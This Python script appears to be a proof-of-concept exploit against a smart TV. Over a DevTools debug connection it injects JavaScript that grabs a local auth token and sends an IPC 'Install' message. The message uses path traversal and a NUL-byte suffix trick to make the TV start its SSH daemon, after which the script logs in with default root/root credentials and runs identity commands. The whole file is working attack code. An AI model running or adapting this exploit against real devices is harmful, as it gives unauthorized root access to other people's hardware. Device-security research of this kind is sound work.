"""Trigger stock sshd via the confirmed IPC write and (on success) try default root/root SSH."""
import json
import socket
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import tv_cdp

PORT = int((HERE / '.debug-port').read_text().strip())

JS = r'''(async () => {
  const out = {token: null, api: null, install: null};
  const tokenResponse = await fetch('http://127.0.0.1:7346/app/get_auth_token', {cache: 'no-store'});
  const tokenJson = await tokenResponse.json();
  out.token = tokenJson.ITEM && tokenJson.ITEM.VALUE;
  const headers = {'Content-Type': 'application/json'};
  if (out.token) headers['AUTH'] = out.token;

  async function ipc(topic, message) {
    const r = await fetch('http://127.0.0.1:7346/ipc/send', {
      method: 'PUT', cache: 'no-store', headers,
      body: JSON.stringify({PROCESS: 'ApplicationController', TOPIC: topic,
                            MESSAGE: message, TIMEOUT_FOR_RESPONSE: 3000})
    });
    return (await r.text()).slice(0, 400);
  }

  out.api = await ipc('APIVersion', '');

  function enc(s) { return new TextEncoder().encode(s); }
  function u32(v) { const a = new Uint8Array(4); new DataView(a.buffer).setUint32(0, v, true); return a; }
  function concat(...parts) {
    let n = 0; for (const p of parts) n += p.length;
    const out = new Uint8Array(n); let o = 0;
    for (const p of parts) { out.set(p, o); o += p.length; }
    return out;
  }
  function buildMessage(filename, data) {
    const fn = enc(filename); const dt = enc(data);
    const bytes = concat(u32(fn.length), fn, u32(0), u32(dt.length), dt);
    let s = '';
    for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
    return s;
  }

  // the MG186-style trigger: /tmp/sshd.up via traversal + NUL + .snap suffix
  const traversal = '../'.repeat(15);
  const sshdUp = buildMessage(traversal + 'tmp/sshd.up\0.snap', '');
  out.install = await ipc('Install', sshdUp);
  return JSON.stringify(out);
})()'''


def port_open(port=22, timeout=1.5):
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((tv_cdp.TV, port))
        s.close()
        return True
    except Exception:
        return False


def try_ssh(username='root', password='root'):
    try:
        import paramiko
    except Exception as e:
        return {'error': 'paramiko import failed: %r' % e}
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(tv_cdp.TV, port=22, username=username, password=password,
                       timeout=10, allow_agent=False, look_for_keys=False,
                       banner_timeout=10, auth_timeout=10)
        stdin, stdout, stderr = client.exec_command(
            'id; sed -n "/^Uid:/p;/^Gid:/p" /proc/self/status; uname -a')
        out = stdout.read().decode('utf-8', 'replace')
        err = stderr.read().decode('utf-8', 'replace')
        client.close()
        return {'ok': True, 'username': username, 'stdout': out, 'stderr': err}
    except Exception as e:
        try:
            client.close()
        except Exception:
            pass
        return {'ok': False, 'username': username, 'error': repr(e)[:300]}
    finally:
        pass


def main():
    client = tv_cdp.CDP(tv_cdp.targets(PORT)[0]['webSocketDebuggerUrl'])
    try:
        client.call('Runtime.enable')
        raw = client.evaluate(JS, timeout_ms=60000)
        data = json.loads(raw)
    finally:
        client.close()
    print('token prefix:', (data.get('token') or '')[:4])
    print('api:', data.get('api'))
    print('install:', data.get('install'))
    print('port 22 immediately:', port_open())
    for i in range(15):
        time.sleep(1)
        if port_open():
            print('port 22 OPEN after', i + 1, 's')
            break
    else:
        print('port 22 still closed after 15s')
        return
    for user, pwd in [('root', 'root')]:
        print('trying ssh', user)
        res = try_ssh(user, pwd)
        print(json.dumps(res, indent=1)[:1200])


if __name__ == '__main__':
    main()
